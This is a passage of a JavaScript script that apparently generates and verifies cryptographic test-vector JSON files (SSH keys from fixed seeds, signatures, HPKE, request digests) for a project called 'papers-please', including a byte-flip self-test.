      { name: "user test key (Ed25519, from a fixed seed, never use)", seed: 'SHA-256("papers-please pp TEST SSH USER KEY 1 - never use")', publicKey: b64url(user.blob), pubLine: ssh.pubLine("ssh-ed25519", user.blob, "ssh-key"), fingerprint: await ssh.fingerprint(user.blob) },
      { name: "OpenSSH's composite test key (public half only)", publicKey: b64url(HYBRID_BLOB), pubLine: HYBRID_PUB_LINE, fingerprint: await ssh.fingerprint(HYBRID_BLOB) },
      ...(await Promise.all(hosts.map(async (h, i) => ({ name: `host test key ${i + 1} (Ed25519, from a fixed seed, never use)`, publicKey: b64url(h.blob), fingerprint: await ssh.fingerprint(h.blob) })))),
    ],
    sessionIds: sids.map((x) => b64url(x)),
    messages,
    data: [
      { name: "userauth, publickey (direct login)", hex: hex(directData), fields: { sessionId: b64url(sids[0]), user: "git", method: "publickey", algorithm: "ssh-ed25519", publicKey: b64url(user.blob) } },
      { name: "userauth, publickey-hostbound (forwarded login)", hex: hex(hostbound), fields: { sessionId: b64url(sids[2]), user: "deploy", method: "publickey-hostbound-v00@openssh.com", algorithm: "ssh-ed25519", publicKey: b64url(user.blob), hostKey: b64url(hosts[2].blob) } },
      { name: "SSHSIG signed data", hex: hex(fromB64url(nonGit.sign.data)), fields: { namespace: "file", hashAlgorithm: "sha256", hash: hex(await sha256(fromB64url(nonGit.sign.sshsig.message))) } },
    ],
    signatureLengths: { "ssh-ed25519": 64, "ssh-mldsa44-ed25519": 2484 },
  });
}

// ---------------------------------------------------------------- build all

async function buildAll() {
  const keys = [await testKey(1), await testKey(2), await testKey(3)];
  await selfChecks(keys);
  const rcpt = await recipient();
  const files = {};
  files["lp-primitives.json"] = lpPrimitives();
  files["env-file.json"] = envFileCases();
  files["display-quoting.json"] = displayQuotingCases();
  files["device-id.json"] = await deviceIdCases(keys);
  files["git-digest.json"] = await gitDigestCases();
  files["script-digest.json"] = await scriptDigestCases();
  files["script-digest-v2.json"] = await scriptDigestV2Cases();
  files["intent.json"] = intentCases();
  files["request-digest.json"] = await requestDigestCases(keys, rcpt);
  files["display.json"] = await displayCases(keys, rcpt);
  files["signature.json"] = await signatureCases(keys);
  files["hpke-rfc9180-a3.json"] = hpkeA3();
  const { git } = await bindings(keys, rcpt);
  const main = { binding: git, requestDigest: await pp.requestDigestHex(git) };
  check(
    "main scenario digest appears in request-digest.json",
    files["request-digest.json"].cases.some((c) => c.requestDigest === main.requestDigest),
  );
  const displayMain = await pp.displayVector(git, { name: "build-box", assurance: "software" });
  const servers = [await serverTestKey(1), await serverTestKey(2)];
  for (const k of servers) check(`${k.id}: BigInt public key equals WebCrypto's`, hex(await p256.webcryptoPublicFromScalar(k.d)) === hex(k.publicKey));
  const release = await hpkeRelease(keys, rcpt, { requestDigest: main.requestDigest, env: git.env }, servers[0]);
  files["hpke-release.json"] = release;
  files["release-signature.json"] = await releaseSignatureCases(keys, rcpt, { requestDigest: main.requestDigest, env: git.env }, servers[0], servers[1], release);
  files["session-ref.json"] = await sessionRefCases(keys, rcpt);
  files["child-env.json"] = childEnvCases();
  files["approval-ref.json"] = await approvalRefCases();
  const signing = await signScenarios(keys[0].deviceId);
  files["sign-request.json"] = await signRequestFile(keys[0].deviceId, signing);
  files["ssh-agent.json"] = await sshAgentFile(signing);
  Object.assign(
    files,
    await wireFiles(keys, rcpt, main, displayMain, {
      approvalId: release.approvalId,
      values: release.values,
      server: servers[0],
      serverSignature: files["release-signature.json"].release.serverSignature,
    }, signing, await v3Scenario(keys, rcpt)),
  );
  // Revision 3 files carry no developer home path (the release redaction lists stay unchanged).
  for (const name of ["intent.json", "script-digest-v2.json", "wire/approvals-v3.json"]) {
    check(`${name}: produced`, name in files);
    check(`${name}: contains no /Users path`, !JSON.stringify(files[name] ?? "").includes("/Users"));
  }
  const out = {};
  for (const [name, obj] of Object.entries(files)) out[name] = JSON.stringify(obj, null, 2) + "\n";
  return out;
}

function listVectorFiles(dir) {
  const out = [];
  const walk = (d) => {
    for (const e of readdirSync(d, { withFileTypes: true })) {
      const p = join(d, e.name);
      if (e.isDirectory()) {
        if (relative(dir, p) === "gen") continue;
        walk(p);
      } else out.push(relative(dir, p).split(sep).join("/"));
    }
  };
  walk(dir);
  return out.sort();
}

function compare(dir, generated) {
  const problems = [];
  for (const [name, text] of Object.entries(generated)) {
    let onDisk;
    try {
      onDisk = readFileSync(join(dir, name));
    } catch {
      problems.push(`${name}: missing`);
      continue;
    }
    if (!onDisk.equals(Buffer.from(text, "utf8"))) problems.push(`${name}: differs from the generator's output`);
    try {
      JSON.parse(onDisk.toString("utf8"));
    } catch {
      problems.push(`${name}: does not parse as JSON`);
    }
  }
  for (const f of listVectorFiles(dir)) if (!(f in generated)) problems.push(`${f}: not produced by the generator`);
  return problems;
}

async function main() {
  const args = process.argv.slice(2);
  const dirArg = args.find((a) => a.startsWith("--dir="));
  const dir = dirArg ? dirArg.slice("--dir=".length) : DEFAULT_DIR;
  const mode = args.includes("--self-test") ? "self-test" : args.includes("--check") ? "check" : "write";
  const generated = await buildAll();
  if (failures.length > 0) {
    for (const f of failures) process.stderr.write(`self-check failed: ${f}\n`);
    process.exit(2);
  }
  if (mode === "write") {
    for (const [name, text] of Object.entries(generated)) {
      mkdirSync(dirname(join(dir, name)), { recursive: true });
      writeFileSync(join(dir, name), text);
    }
    process.stdout.write(`wrote ${Object.keys(generated).length} files to ${dir}\n`);
    return;
  }
  const problems = compare(dir, generated);
  if (mode === "check") {
    for (const p of problems) process.stderr.write(`${p}\n`);
    process.stdout.write(problems.length === 0 ? `check: ${Object.keys(generated).length} files match\n` : `check: ${problems.length} problem(s)\n`);
    process.exit(problems.length === 0 ? 0 : 1);
  }
  // self-test: the tree must match, and one flipped byte in any file must be reported for that file.
  if (problems.length > 0) {
    for (const p of problems) process.stderr.write(`${p}\n`);
    process.exit(1);
  }
  const tmp = mkdtempSync(join(tmpdir(), "pp-vectors-"));
  try {
    let bad = 0;
    for (const name of Object.keys(generated)) {
      const copy = join(tmp, "t");
      rmSync(copy, { recursive: true, force: true });
      cpSync(dir, copy, { recursive: true, filter: (src) => relative(dir, src) !== "gen" });
      const p = join(copy, name);
      const buf = readFileSync(p);
      const at = Math.floor(buf.length / 2);
      buf[at] ^= 0x01;
      writeFileSync(p, buf);
      const found = compare(copy, generated);
      if (!(found.length >= 1 && found.every((f) => f.startsWith(`${name}:`)))) {
        bad++;
        process.stderr.write(`self-test: flipping a byte in ${name} gave ${JSON.stringify(found)}\n`);
      }
    }
    process.stdout.write(bad === 0 ? `self-test: ${Object.keys(generated).length} files, every flipped byte reported\n` : `self-test: ${bad} failure(s)\n`);
    process.exit(bad === 0 ? 0 : 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
}

await main();
